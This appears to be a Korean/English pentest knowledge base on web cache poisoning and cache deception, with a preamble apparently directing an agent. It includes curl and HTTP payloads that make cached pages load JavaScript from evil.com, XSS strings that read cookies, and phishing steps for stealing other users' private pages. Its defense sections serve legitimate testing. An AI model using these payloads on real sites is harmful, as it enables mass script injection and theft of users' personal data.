> 구조: 상반부 원문은 메인 라인(unkeyed / 스푸핑); 하반부는 보충 + 문서 말미 부록으로 심화. 먼저 캐시 키를 확인한 뒤 포이즈닝을 공격. 짧은 표의 「캐시 스푸핑으로 세션 페이지 탈취」는 기존 「4. Web 캐시 스푸핑」 아래에 있으니 제목으로 검색하면 됨.
>
> 작성 여부는 오직 `~/.grok/rules/vuln-report-format.md`만 기준으로 함. 캐시 키만 탐지되고 포이즈닝/세션 탈취가 없으면 → 포이즈닝/세션 탈취를 계속 추적. 세션 개인 페이지/청구서/`/api/me`가 있으면 접미사를 공격할 수 있고, 먼저 `X-Cache`를 볼 필요는 없음. 이런 페이지가 없으면 표를 채우기 위해 빈 `.css`를 추가하지 말 것.

## 1. 기존 지식 베이스

# 캐시 포이즈닝 테스트 매뉴얼

## 1. Web 캐시 포이즈닝 원리

### 핵심 개념

```
캐시 키(Cache Key): 캐시 항목의 고유 식별자 결정
  일반적으로 포함: Host, Path, Query String

Unkeyed 입력: 캐시 키에는 없지만 응답 내용에 영향을 주는 입력
  예: X-Forwarded-Host, User-Agent, Cookie

공격 원리:
1. unkeyed 입력 찾기
2. 악성 요청 구성, 응답에 악성 콘텐츠 포함
3. 응답이 캐시됨
4. 다른 사용자가 동일한 URL에 접근하여 오염된 캐시를 획득
```

---

## 2. 캐시 키 분석

### 2.1 캐시 동작 식별

```bash
# 동일한 요청을 두 번 전송하고 응답 헤더 관찰
curl -I "https://target.com/page" -H "X-Test: 1"
curl -I "https://target.com/page" -H "X-Test: 2"

# 응답 헤더에 주목:
# X-Cache: HIT / MISS
# CF-Cache-Status: HIT / MISS (Cloudflare)
# Age: 123 (캐시 존재 시간)
# Cache-Control: max-age=3600
```

### 2.2 Unkeyed 입력 테스트

```python
import requests

def test_unkeyed_inputs(url):
    """어떤 입력이 캐시 키에 없는지 테스트"""
    
    headers_to_test = [
        "X-Forwarded-Host",
        "X-Forwarded-Scheme",
        "X-Original-URL",
        "X-Rewrite-URL",
        "X-Forwarded-Proto",
        "X-Host",
        "X-Forwarded-Server",
        "User-Agent",
        "Accept-Language",
        "Cookie",
    ]
    
    for header in headers_to_test:
        # 고유값이 포함된 요청 전송
        unique_value = f"test-{header}-123"
        r1 = requests.get(url, headers={header: unique_value})
        
        # 다시 요청(해당 헤더 없이)
        r2 = requests.get(url)
        
        # r2 응답에 unique_value가 포함되면 → 해당 헤더는 unkeyed
        if unique_value in r2.text:
            print(f"[!] Unkeyed 입력 발견: {header}")
            print(f"    응답에 포함됨: {unique_value}")
```

---

## 3. 일반적인 Unkeyed 입력

### 3.1 X-Forwarded-Host

```bash
# 공격: 리소스 로드 경로 수정
curl "https://target.com/" \
  -H "X-Forwarded-Host: attacker.com"

# 응답에 포함된 경우:
<script src="//attacker.com/static/js/app.js"></script>

# 결과: 캐시가 오염되어 모든 사용자가 공격자의 JS를 로드하게 됨
```

### 3.2 X-Forwarded-Scheme / X-Forwarded-Proto

```bash
# 공격: HTTPS를 HTTP로 다운그레이드
curl "https://target.com/" \
  -H "X-Forwarded-Scheme: http"

# 응답의 링크가 다음으로 바뀔 수 있음:
<link href="http://target.com/style.css">

# 결과: 중간자 공격 위험
```

### 3.3 X-Original-URL / X-Rewrite-URL

```bash
# 공격: 오류 페이지를 정상 URL에 캐시
curl "https://target.com/normal-page" \
  -H "X-Original-URL: /admin/secret"

# 백엔드가 X-Original-URL로 라우팅하지만 캐시는 원래 URL을 사용하는 경우
# 결과: /normal-page가 /admin/secret의 내용으로 캐시됨
```

### 3.4 UTM 매개변수

```bash
# 마케팅 매개변수는 보통 캐시 키에 포함되지 않음
curl "https://target.com/?utm_source=<script>alert(1)</script>"

# 응답에서 해당 매개변수가 반사되면:
<div>출처: <script>alert(1)</script></div>

# 결과: XSS가 캐시됨
```

---

## 4. 웹 캐시 기만

### 캐시 기만으로 세션 페이지 탈취(짧은 표에 포인터가 있음)

식별: 로그인 후 개인 페이지, 청구서, `/api/me`, 설정 페이지. `X-Cache` / `Age` / `Via`가 있으면 식별이 더 쉽지만 **전제 조건은 아니다**.

공격:

1. 로그인하지 않은 상태로 먼저 원래 path를 요청하고 기준선을 기록한다(401 / 로그인 페이지 / 비어 있음이어야 함).
2. **세션이 있는 상태로** 같은 페이지를 열고, 이어서 `원본 path/x.css`, `원본 path;.css`, `원본 path%2f.css`를 요청한다.
3. `X-Cache: HIT` / `Age`가 증가했는지 확인한다. 그다음 **비로그인 상태로** 같은 접미사가 붙은 URL을 요청한다.

성공으로 간주: 비로그인 상태로 **다른 사람의** 개인 페이지/청구서/세션 페이지 본문(이름, 휴대폰 번호, Cookie 페이지)을 가져온 경우. CSS 껍데기만 HIT 한 것은 인정하지 않는다.

오탐: `Cache-Control: no-store`; 접미사가 애플리케이션에서 404 처리됨; 피해자가 먼저 클릭해야 캐시되고, 당신 쪽에서는 타인 데이터를 얻지 못함. 단일 사이트에서 안 맞았다고 짧은 표의 이 행을 삭제하지 않는다. 세션 페이지가 있으면 바로 요청할 수 있고, 캐시 헤더를 먼저 볼 필요는 없다. 개인 페이지/청구서가 없으면 표를 채우기 위해 접미사를 억지로 추가하지 않는다.

포이즈닝(unkeyed 헤더로 다른 사람 페이지를 당신의 JS로 바꾸는 것)은 별도 항목이며, 세부 사항은 후반부 보충 설명과 첨부 자료에 있다.

### 4.1 경로 혼동

```bash
# 원리: 캐시와 애플리케이션의 경로 해석 불일치

# 공격 1: 정적 리소스 확장자
curl "https://target.com/profile/victim.css"

# 캐시: CSS 파일로 간주하여 캐싱
# 애플리케이션: .css를 무시하고 /profile/victim의 내용을 반환
# 결과: 피해자의 개인정보가 공개 CSS 파일로 캐시됨

# 공격 2: 경로 매개변수
curl "https://target.com/profile;.css"
curl "https://target.com/profile%2f.css"
curl "https://target.com/profile%2e%2e%2fstatic/style.css"
```

### 4.2 피해자 방문 유도

```html
<!-- 공격자가 피싱 이메일을 전송 -->
<img src="https://target.com/profile/victim.css">

<!-- 피해자가 클릭하면 개인정보가 캐시됨 -->
<!-- 공격자가 동일한 URL에 접근해 캐시된 민감 정보를 획득 -->
```

---

## 5. 캐시 키 정규화 차이

### 5.1 인코딩 차이

```bash
# 캐시와 애플리케이션의 URL 인코딩 처리 방식이 다름

# 요청 1
curl "https://target.com/page?param=value"

# 요청 2
curl "https://target.com/page?param=%76%61%6c%75%65"

# 캐시는 둘을 다르게 보지만 애플리케이션은 같게 보는 경우
# 캐시를 우회해 애플리케이션에 직접 접근할 수 있음
```

### 5.2 경로 정규화

```bash
# 요청 1
curl "https://target.com/page"

# 요청 2
curl "https://target.com/./page"
curl "https://target.com//page"
curl "https://target.com/page/"

# 정규화 차이로 캐시 우회 또는 캐시 포이즈닝이 발생할 수 있음
```

---

## 6. CDN 특화 기법

### 6.1 Cloudflare

```bash
# Cloudflare 캐시 키: Host + Path + Query String (sorted)

# Unkeyed 입력:
# - CF-Connecting-IP
# - CF-IPCountry
# - CF-Visitor
# - Cookie (일부)

# 테스트
curl "https://target.com/" \
  -H "CF-Connecting-IP: 127.0.0.1"
```

### 6.2 Akamai

```bash
# Akamai 캐시 키: 구성 가능, 일반적으로 Host + Path 포함

# Unkeyed 입력:
# - True-Client-IP
# - X-Forwarded-For
# - Pragma: akamai-x-cache-on (디버그 헤더)

# 테스트
curl "https://target.com/" \
  -H "True-Client-IP: 127.0.0.1" \
  -H "Pragma: akamai-x-cache-on"
```

### 6.3 Fastly

```bash
# Fastly 캐시 키: Host + Path + Query String

# Unkeyed 입력:
# - Fastly-Client-IP
# - X-Forwarded-Host
# - Surrogate-Key (캐시 태그)

# 테스트
curl "https://target.com/" \
  -H "X-Forwarded-Host: attacker.com"
```

---

## 7. 테스트 도구

### 7.1 Param Miner (Burp 플러그인)

```
기능:
- unkeyed 입력 자동 감지
- 캐시 키 구성 테스트
- 캐시 포이즈닝 기회 식별

사용:
1. Burp → Extender → BApp Store → Param Miner
2. 요청 우클릭 → Extensions → Param Miner → Guess headers
3. 결과 확인
```

### 7.2 수동 테스트 스크립트

```python
import requests
import hashlib

def test_cache_poisoning(url, header, value):
    """캐시 포이즈닝 테스트"""
    
    # 고유 식별자 생성
    unique_id = hashlib.md5(f"{header}{value}".encode()).hexdigest()[:8]
    
    # 포이즈닝 요청 전송
    poison_value = f"{value}-{unique_id}"
    r1 = requests.get(url, headers={header: poison_value})
    
    print(f"[*] 포이즈닝 요청 전송: {header}: {poison_value}")
    print(f"    응답 상태: {r1.status_code}")
    print(f"    캐시 상태: {r1.headers.get('X-Cache', 'Unknown')}")
    
    # 캐시 적용 대기
    import time
    time.sleep(2)
    
    # 정상 요청 전송(악성 헤더 없음)
    r2 = requests.get(url)
    
    print(f"[*] 정상 요청 전송")
    print(f"    응답 상태: {r2.status_code}")
    print(f"    캐시 상태: {r2.headers.get('X-Cache', 'Unknown')}")
    
    # 캐시 중독 여부 확인
    if unique_id in r2.text:
        print(f"[!] 캐시 중독 성공!")
        print(f"    응답에 포함됨: {unique_id}")
        return True
    else:
        print(f"[-] 캐시 중독 실패")
        return False

# 사용 예시
url = "https://target.com/"
headers_to_test = [
    ("X-Forwarded-Host", "attacker.com"),
    ("X-Forwarded-Scheme", "http"),
    ("X-Original-URL", "/admin"),
]

for header, value in headers_to_test:
    test_cache_poisoning(url, header, value)
    print("-" * 80)
```

### 7.3 캐시 키 탐지

```python
def detect_cache_key(url):
    """캐시 키 구성 탐지"""
    
    import random
    
    components = {
        "Host": f"test{random.randint(1000,9999)}.com",
        "Path": f"/test{random.randint(1000,9999)}",
        "Query": f"?test={random.randint(1000,9999)}",
        "Method": "POST",
        "Body": f"test={random.randint(1000,9999)}",
    }
    
    results = {}
    
    # 각 구성 요소 테스트
    for component, value in components.items():
        # 요청을 두 번 보내고, 두 번째 요청에서 해당 컴포넌트를 수정합니다
        r1 = requests.get(url)
        cache_status_1 = r1.headers.get('X-Cache', 'Unknown')
        
        if component == "Host":
            r2 = requests.get(url, headers={"Host": value})
        elif component == "Path":
            r2 = requests.get(url + value)
        elif component == "Query":
            r2 = requests.get(url + value)
        elif component == "Method":
            r2 = requests.post(url)
        elif component == "Body":
            r2 = requests.post(url, data=value)
        
        cache_status_2 = r2.headers.get('X-Cache', 'Unknown')
        
        # 두 번째가 MISS라면 해당 컴포넌트가 캐시 키에 있음을 의미합니다
        if cache_status_2 == "MISS":
            results[component] = "In cache key"
        else:
            results[component] = "Not in cache key"
    
    return results
```

---

## 8. 활용 시나리오

### 8.1 XSS 캐시 포이즈닝

```bash
# 반사 XSS 지점을 찾습니다
curl "https://target.com/search?q=<script>alert(1)</script>"

# 해당 페이지가 캐시되면 모든 사용자가 접근할 때 XSS가 발생합니다
```

### 8.2 피싱 페이지 캐시

```bash
# 홈페이지를 오염시켜 피싱 콘텐츠를 표시합니다
curl "https://target.com/" \
  -H "X-Forwarded-Host: attacker.com"

# 응답에 공격자의 JS를 로드하여 가짜 로그인 상자를 표시합니다
```

### 8.3 민감 정보 유출

```bash
# 캐시 속임수로 개인 정보를 공개 리소스로 캐시합니다
curl "https://target.com/profile/victim.css"

# 공격자가 동일한 URL에 접근하여 피해자 정보를 획득합니다
```

---

## 9. 보호 검사

```python
# 보호 기능 여부 감지

# 1. 엄격한 캐시 키
# 특징: 응답에 영향을 주는 모든 입력이 캐시 키에 포함됨

# 2. 입력 검증
# 특징: 비정상적인 X-Forwarded-* 헤더 거부

# 3. 캐시 격리
# 특징: 민감한 페이지는 캐시되지 않음(Cache-Control: no-store)

# 4. 응답 헤더 검사
# 특징: 응답에 unkeyed 입력을 반영하지 않음
```

---

## 11. 참고 자료

```
# Web Cache Poisoning 연구
https://portswigger.net/research/practical-web-cache-poisoning

# Web Cache Deception 연구
https://omergil.blogspot.com/2017/02/web-cache-deception-attack.html

# Burp Param Miner
https://github.com/PortSwigger/param-miner
```

---

## 2. 보충: web-cache

### web-cache

### Web Cache Deception

## 1. CORE CONCEPTS

### Web Cache Deception (steal authenticated data)

The attacker tricks a victim into requesting their authenticated page at a URL that the cache considers static:

```
Victim visits: https://target.com/account/profile/nonexistent.css
→ Application ignores "nonexistent.css", serves /account/profile (with auth data)
→ CDN sees .css extension → caches the response
→ Attacker fetches: https://target.com/account/profile/nonexistent.css
→ CDN serves cached authenticated content → attacker reads victim's data
```

### Web Cache Poisoning (serve malicious content)

The attacker manipulates unkeyed request components (headers, cookies) to make the cache store a malicious response:

```
GET /page HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
→ Application generates: <script src="https://evil.com/js/app.js">
→ Cache stores this response
→ Normal users hit cache → load attacker's JavaScript
```

---

## 2. CACHE DECEPTION — ATTACK METHODOLOGY

### Step 1: Identify Cacheable Path Patterns

CDNs typically cache by file extension:
```text
.css  .js  .jpg  .png  .gif  .svg  .ico
.woff .woff2  .ttf  .pdf  .json (sometimes)
```

### Step 2: Test Path Confusion

```text
### Append static extension to authenticated endpoint:
https://target.com/api/me/info.css
https://target.com/account/profile/x.js
https://target.com/settings/avatar.png
https://target.com/dashboard/data.json

### Path traversal style:
https://target.com/account/profile/..%2fstatic/app.css
```

### Step 3: Verify Caching

```bash
### Request as victim (authenticated):
curl -H "Cookie: session=VICTIM" https://target.com/account/profile/x.css

### Check response headers:
### X-Cache: MISS (first request)
### Age: 0

### Request again as attacker (no auth):
curl https://target.com/account/profile/x.css

### Check response:
### X-Cache: HIT
### Contains victim's authenticated content? → vulnerable
```

### Step 4: Deliver to Victim

Send the crafted URL to victim via phishing, message, or embed:
```
https://target.com/account/profile/tracking.gif
```

---

## 3. CACHE POISONING — ATTACK METHODOLOGY

### Unkeyed Input Discovery

Cache keys typically include: `Host`, URL path, query string.
These are typically NOT in the cache key: `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, cookies, custom headers.

```bash
### Test if X-Forwarded-Host is reflected but not keyed:
curl -H "X-Forwarded-Host: evil.com" https://target.com/page
### If response contains evil.com and caches → poisonable
```

### Common Unkeyed Headers

```text
X-Forwarded-Host      X-Forwarded-Scheme    X-Forwarded-Proto
X-Original-URL        X-Rewrite-URL         X-Host
X-Forwarded-Server    Forwarded             True-Client-IP
```

### Cache Poisoning via Host Header

```
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

→ Response: <link href="//evil.com/static/main.css">
→ Cached → all users load attacker's CSS/JS
```

---

## 4. PATH NORMALIZATION DIFFERENCES

The key to cache deception: **CDN and application normalize paths differently**.

| Component | Behavior |
|---|---|
| CDN (Cloudflare, Akamai) | Caches based on full URL path including extension |
| Application (Rails, Django, Express) | May ignore trailing path segments or extensions |
| Reverse proxy (Nginx) | May strip or rewrite path before forwarding |

```text
### Application treats these as equivalent:
/account/profile
/account/profile/anything
/account/profile/x.css
/account/profile;.css

### CDN treats .css as cacheable static asset
→ Mismatch = vulnerability
```

---

## 5. CACHE POISONING REAL-WORLD PATTERN

### X-Forwarded-Host → Open Graph / Meta Tag Injection

```text
### Target page uses X-Forwarded-Host to generate meta tags:
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

### Response:
<meta property="og:image" content="https://evil.com/assets/logo.png">
### or:
<link rel="canonical" href="https://evil.com/">

### If response is cached → all users see evil.com references
### Impact: XSS via injected JS path, phishing via canonical redirect, SEO hijack
```

### Cache Deception with Path Separator Tricks

```text
### Semicolon (treated as path parameter by some frameworks):
/account/profile;.css

### Encoded separators:
/account/profile%2F.css

### Trailing dot/space:
/account/profile/.css
/account/profile .css
```

---

## 6. DEFENSE

### For Cache Deception

- Cache only explicitly static paths (e.g., `/static/*`, `/assets/*`)
- Never cache based on file extension alone
- Set `Cache-Control: no-store, private` on authenticated endpoints
- Use `Vary: Cookie` to prevent cross-user cache hits

### For Cache Poisoning

- Include all reflected headers in cache key
- Validate and sanitize `X-Forwarded-*` headers
- Use `Cache-Control: no-cache` for dynamic content
- Strip unknown headers at CDN edge

---

## 6. TESTING CHECKLIST

```
□ Identify CDN/cache layer (X-Cache, Age, Via headers)
□ Append .css/.js/.png to authenticated API endpoints
□ Check if response is cached (X-Cache: HIT on second request)
□ Test path separators: /x.css, ;.css, %2F.css
□ Test unkeyed headers: X-Forwarded-Host, X-Original-URL
□ Verify Cache-Control headers on sensitive endpoints
□ Check Vary header presence
□ Test with and without authentication
```


---


## 첨부: CACHE_POISONING_TECHNIQUES

### Web Cache Poisoning Techniques — Advanced Reference


## 1. WEB CACHE POISONING vs WEB CACHE DECEPTION

These are **distinct attack classes** — do not confuse them.

| Aspect | Cache Poisoning | Cache Deception |
|---|---|---|
| **Goal** | Serve **malicious content** to all users | Steal **victim's authenticated data** |
| **Who triggers** | Attacker sends poisoning request | Victim visits crafted URL |
| **What gets cached** | Attacker-controlled response (XSS, redirect) | Victim's authenticated response |
| **Who is harmed** | All users who hit the cache | The specific victim whose data is cached |
| **Attacker's role** | Active (sends request with unkeyed poison) | Passive (waits for victim, then reads cache) |
| **Key technique** | Unkeyed input manipulation | Path confusion / extension appending |
| **Detection signal** | Response contains unexpected injected content | Authenticated content accessible without auth |

### Attack Flow Comparison

```
CACHE POISONING:
  Attacker → sends request with X-Forwarded-Host: evil.com
  → Cache stores response with evil.com references
  → Normal users get poisoned response

CACHE DECEPTION:
  Attacker → tricks victim into visiting /profile/x.css
  → Server returns victim's profile data (ignores x.css)
  → Cache stores response (thinks it's static CSS)
  → Attacker fetches /profile/x.css → reads victim's data
```

---

## 2. UNKEYED HEADER POISONING

### 2.1 Cache Key Basics

The **cache key** is what the cache uses to determine if a stored response matches a request. Typically includes:
- HTTP method
- Host header
- URL path
- Query string (sometimes)

**NOT typically included** (= unkeyed):
- Most request headers
- Cookies (sometimes)
- Request body (for GET)

If an unkeyed input is **reflected** in the response, it can be poisoned.

### 2.2 X-Forwarded-Host Poisoning

The most common cache poisoning vector.

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

HTTP/1.1 200 OK
...
<script src="https://evil.com/static/app.js"></script>
```

If `X-Forwarded-Host` is not in the cache key but is reflected in the response → poison stores `evil.com` JavaScript for all users requesting `/`.

**Common reflection points**:
- `<script src="...">` and `<link href="...">`
- Open Graph meta tags: `<meta property="og:url" content="...">`
- Canonical links: `<link rel="canonical" href="...">`
- Resource prefetch: `<link rel="dns-prefetch" href="...">`
- Dynamic import maps

### 2.3 X-Forwarded-Scheme / X-Forwarded-Proto

Forces HTTPS → HTTP downgrade in cached response:

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Scheme: http

HTTP/1.1 301 Moved
Location: http://target.com/    ← now HTTP, not HTTPS
```

Cache stores a redirect to HTTP → MITM opportunity for all cached users.

### 2.4 X-Original-URL / X-Rewrite-URL

Some frameworks (IIS/ASP.NET, Symfony) use these headers to override the request path:

```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /admin/delete-user?id=1

Cache key = GET /
But server processes /admin/delete-user?id=1
Response gets cached under /
```

### 2.5 Multiple Host Headers

```http
GET / HTTP/1.1
Host: target.com
Host: evil.com

### Some caches key on first Host, some apps use last Host
### If cache keys on target.com but app reflects evil.com → poisoned
```

### 2.6 X-Forwarded-Port

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Port: 1337

### If port is reflected in absolute URLs:
### <a href="https://target.com:1337/path">
### May cause resource loading failures → DoS via cache poisoning
```

### 2.7 Discovery Methodology

```bash
### Step 1: Identify cache (check response headers)
curl -v https://target.com/ 2>&1 | grep -i "x-cache\|age\|via\|cf-cache"

### Step 2: Find reflected unkeyed headers
### Send request with unique header values:
curl -H "X-Forwarded-Host: canary123.com" https://target.com/ | grep "canary123"
curl -H "X-Forwarded-Scheme: canary" https://target.com/ | grep "canary"
curl -H "X-Original-URL: /canary" https://target.com/ | grep "canary"

### Step 3: Verify it's unkeyed
### Send normal request → check if canary value is in cached response:
curl https://target.com/ | grep "canary123"
### If found → successfully poisoned

### Tool: Param Miner (Burp extension) automates unkeyed header discovery
```

---

## 3. UNKEYED PARAMETER POISONING

### 3.1 Concept

Some query parameters are excluded from the cache key (for tracking, analytics, etc.) but are reflected in the response.

### 3.2 Common Unkeyed Parameters

```
utm_content      utm_source       utm_medium       utm_campaign
utm_term         fbclid           gclid            _ga
dclid            msclkid          mc_eid           ref
callback         jsonp            _                cb
```

### 3.3 Example Attack

```http
GET /page?utm_content="><script>alert(1)</script> HTTP/1.1
Host: target.com

HTTP/1.1 200 OK
...
<a href="/page?utm_content="><script>alert(1)</script>">Share</a>
```

Cache key: `GET /page` (utm_content excluded)
Response: contains XSS payload
Result: all users visiting `/page` get XSS.

### 3.4 Parameter Discovery

```bash
### Burp Param Miner: "Guess query parameters" scan

### Manual: append unique parameter and check if cache key changes
curl "https://target.com/page?cachebuster=abc123" -v
### → X-Cache: MISS (new cache entry? or same as /page?)

curl "https://target.com/page" -v
### → X-Cache: HIT and response matches previous? Then /page is the key (query excluded)
### → X-Cache: MISS? Then query IS in the key
```

### 3.5 Reflected Parameter in JavaScript

```http
GET /page?callback=alert HTTP/1.1

HTTP/1.1 200 OK
<script>
var config = {
  callback: "alert",  // reflected from query parameter
  ...
};
</script>
```

If `callback` is excluded from cache key but reflected in JavaScript:

```http
GET /page?callback=alert(document.cookie)// HTTP/1.1
```

Cached for all users requesting `/page`.

---

## 4. FAT GET CACHE POISONING

### 4.1 Concept

Some origins accept and process GET request **body** (despite RFC discouraging it). If the cache ignores the body (not in cache key) but the origin reflects body content, the response can be poisoned.

### 4.2 Example

```http
GET /api/config HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

callback=alert(1)

HTTP/1.1 200 OK
Content-Type: application/javascript
Cache-Control: public, max-age=3600

alert(1)({"theme":"default","lang":"en"})
```

Cache key: `GET /api/config` (body not included)
Response: contains attacker's callback value
Result: all users get `alert(1)` when loading `/api/config`.

### 4.3 Detection

```bash
### Step 1: Check if origin processes GET body
curl -X GET https://target.com/api/endpoint \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "param=canary_value"
### Check if canary_value appears in response

### Step 2: Check if response is cached
curl https://target.com/api/endpoint
### Check X-Cache header and whether canary_value persists

### If canary in cached response → Fat GET poisoning confirmed
```

### 4.4 Frameworks That Process GET Body

| Framework | GET Body Processing |
|---|---|
| Ruby on Rails | Yes (parsed by default) |
| Express.js | Depends on middleware (body-parser) |
| Django | Yes (request.POST populated for GET with body) |
| Flask | Yes (request.form available) |
| ASP.NET | Depends on model binding configuration |
| Spring | Depends on `@RequestBody` annotation |

---

## 5. PARAMETER CLOAKING

### 5.1 Semicolon as Parameter Separator

Some platforms treat `;` as a parameter separator, others don't:

```http
GET /page?legit=value;poison=xss HTTP/1.1

### Ruby on Rails: parses as two params: legit=value, poison=xss
### PHP: parses as one param: legit=value;poison=xss
### Cache (Varnish): may key on "legit=value;poison=xss" as opaque string
```

**Exploit**: if cache keys on full query string but back-end parses `;` as separator:

```http
GET /page?legit=value;callback=alert(1) HTTP/1.1

### Cache key: /page?legit=value;callback=alert(1)
### Origin parses: legit=value AND callback=alert(1)
### Response reflects: alert(1) in callback
### Next request to /page?legit=value;callback=alert(1) gets poisoned response
```

### 5.2 Different Delimiter Parsing

| Platform | `;` Behavior | `&` Behavior |
|---|---|---|
| PHP | Literal (part of value) | Parameter separator |
| Ruby on Rails | Parameter separator | Parameter separator |
| Java (Servlet) | Parameter separator (`;` in path = path parameter) | Parameter separator |
| ASP.NET | Depends on configuration | Parameter separator |
| Node.js (querystring) | Literal | Parameter separator |
| Python (urllib) | Can be configured as separator | Parameter separator |

### 5.3 Duplicate Parameters

```http
GET /page?param=safe&param=<script>alert(1)</script> HTTP/1.1

### Cache may key on first occurrence: param=safe
### Origin may use last occurrence: param=<script>alert(1)</script>
```

| Platform | Duplicate Parameter Behavior |
|---|---|
| PHP | Last value wins |
| ASP.NET | Comma-joined (both values) |
| Ruby on Rails | Last value wins |
| Python Flask | First value wins |
| Java Servlet | First value wins (`getParameter`), all values (`getParameterValues`) |
| Node.js Express | Array of all values |

### 5.4 URL Path Parameter Cloaking

```http
### Semicolons in URL path (Java servlet path parameters):
GET /page;jsessionid=abc;param=value HTTP/1.1

### Tomcat/Jetty: strips ;param=value from path
### Cache: may include full path in key or strip differently
```

---

## 6. CDN-SPECIFIC BEHAVIOR

### 6.1 Cloudflare

```
### Cache status header: cf-cache-status
### Values: HIT, MISS, EXPIRED, DYNAMIC, BYPASS

### Default caching: by file extension (.js, .css, .png, etc.)
### Query strings: included in cache key by default
### Headers in key: Host only

### Page Rules: can force cache of HTML / API responses
### Cache-Control respected: yes

### Bypass methods:
### - Set Cache-Control: no-cache on origin
### - Use __cf_chl_jschl_tk__ (Cloudflare challenge token) — not in key

### Interesting behaviors:
### - Cloudflare Workers can modify cache key
### - cf-connecting-ip header added (unkeyed, may be reflected)
### - True-Client-IP header (unkeyed on some plans)
```

### 6.2 AWS CloudFront

```
### Cache status header: x-cache (Hit from cloudfront / Miss from cloudfront)
### Also: x-amz-cf-id, x-amz-cf-pop

### Default cache key: Host + URI path + query string
### Query strings: can be configured (all, none, whitelist)
### Headers in key: configurable via Cache Policy (Host, Accept, etc.)
### Cookies in key: configurable (all, none, whitelist)

### Gotchas:
### - Default: query strings NOT in cache key (must configure)
### - Default: cookies NOT in cache key
### - Can whitelist specific headers/cookies into key

### Poisoning opportunity:
### If query strings excluded → append reflected param → poison
### If X-Forwarded-Host not in key but reflected → classic poisoning
```

### 6.3 Akamai

```
### Cache status header: X-Cache (TCP_HIT, TCP_MISS)
### Also: X-Akamai-Request-ID

### Cache key (default): Host + path + query (configurable)
### "Cache ID Modification" feature: custom key composition
### "Remove Vary Header" feature: strips Vary

### Interesting behaviors:
### - Pragma: akamai-x-cache-on (enable cache debug)
### - Pragma: akamai-x-get-cache-key (reveal cache key)
### - Akamai-Transform header (can affect response)
### - True-Client-IP (unkeyed, may be reflected)

### Revealing cache key (if debug enabled):
curl -H "Pragma: akamai-x-get-cache-key" https://target.com/ -v
```

### 6.4 Varnish

```
### Cache status header: X-Varnish (two IDs = HIT, one ID = MISS)
### Also: Age, Via (varnish)

### Default cache key: req.url (path + query)
### VCL customization: hash_data() in vcl_hash
### Default: does NOT cache requests with Cookie header

### Interesting behaviors:
### - obj.hits indicates number of cache hits
### - X-Varnish-Cache header (custom)
### - Builtin: strips If-Modified-Since on cache hit

### VCL key inspection:
### If you have access to VCL config, look at vcl_hash for key composition
### sub vcl_hash {
###   hash_data(req.url);
###   hash_data(req.http.host);
### }
```

### 6.5 Fastly

```
### Cache status header: X-Cache (HIT, MISS)
### Also: X-Served-By, X-Cache-Hits, X-Timer

### Fastly uses Varnish under the hood
### VCL-based configuration
### Default cache key: URL + Host
### Surrogate-Control header: overrides Cache-Control for CDN
### Fastly-Debug: 1 (if enabled → reveals cache details)

### Interesting behaviors:
### - Surrogate-Key header for purge targeting
### - stale-while-revalidate support
### - ESI (Edge Side Includes) support — can be attack vector
```

### 6.6 CDN Cache Key Comparison

| CDN | Default Cache Key Components | Query String Default | Cookie Default |
|---|---|---|---|
| Cloudflare | Host + path + query | Included | Excluded |
| CloudFront | Host + path (query configurable) | Excluded by default | Excluded |
| Akamai | Host + path + query | Included | Excluded |
| Varnish | URL (path + query) | Included | Excluded (no cache with Cookie) |
| Fastly | Host + URL | Included | Excluded |
| Nginx (proxy_cache) | `$scheme$proxy_host$request_uri` | Included | Excluded |

---

## 7. VARY HEADER MANIPULATION

### 7.1 How Vary Works

The `Vary` header tells caches which request headers affect the response. Cache must store separate entries for different values of Vary'd headers.

```http
HTTP/1.1 200 OK
Vary: Accept-Encoding, Accept-Language
```

This means: cache must key on `Accept-Encoding` AND `Accept-Language` values.

### 7.2 Cache Partitioning Attack

If `Vary` doesn't include a header that the application uses to generate different content:

```http
### Application returns different content based on User-Agent:
GET / HTTP/1.1
User-Agent: Mozilla/5.0 (mobile)
→ Returns mobile version

GET / HTTP/1.1  
User-Agent: Mozilla/5.0 (desktop)
→ Returns desktop version

### If Vary does NOT include User-Agent:
### Cache stores one response for all User-Agent values
### Attacker can poison mobile users with desktop content (or vice versa)
```

### 7.3 Vary Header Injection

If attacker can influence the Vary header value:

```http
### Application sets Vary based on request:
Vary: Accept-Encoding, X-Custom-Header

### If attacker adds X-Custom-Header:
GET / HTTP/1.1
X-Custom-Header: unique-value

### Cache creates new partition for this unique value
### Attacker poisons only this partition
### Then links victim to URL with same X-Custom-Header value
```

### 7.4 Vary: * (Wildcard)

```http
Vary: *
```

Tells cache to never serve cached version. Some caches respect this, others ignore it.

| CDN | Vary: * Behavior |
|---|---|
| Cloudflare | Does not cache |
| CloudFront | Does not cache |
| Varnish | Depends on VCL config |
| Nginx | Does not cache (default) |

### 7.5 Missing Vary as a Vulnerability

```
### Application returns personalized content:
GET /dashboard HTTP/1.1
Cookie: session=USER_A_TOKEN
→ Returns User A's dashboard

### If response lacks Vary: Cookie AND cache stores it:
### → User B requests /dashboard → gets User A's cached dashboard
### This IS cache deception (without the victim needing to visit a crafted URL)
```

---

## 8. ADVANCED TECHNIQUES

### 8.1 Cache Poisoning via Error Pages

```http
### Trigger a 404 with injected content:
GET /nonexistent%0D%0AX-Injected:%20yes HTTP/1.1
Host: target.com

### If 404 page reflects the requested path and is cached:
### All users requesting this path get the injected error page
```

### 8.2 Edge Side Includes (ESI) Injection

```http
### If CDN supports ESI and reflects unkeyed input:
GET / HTTP/1.1
X-Forwarded-Host: evil.com

Response:
<esi:include src="http://evil.com/xss.html"/>

### ESI is processed by the cache/CDN → fetches and includes evil content
```

### 8.3 Poisoning via Response Header Injection

```http
### If unkeyed header is reflected in response headers:
GET / HTTP/1.1
X-Custom: value\r\nSet-Cookie: admin=true

### Response:
X-Custom: value
Set-Cookie: admin=true

### Cached → all users get the injected Set-Cookie
```

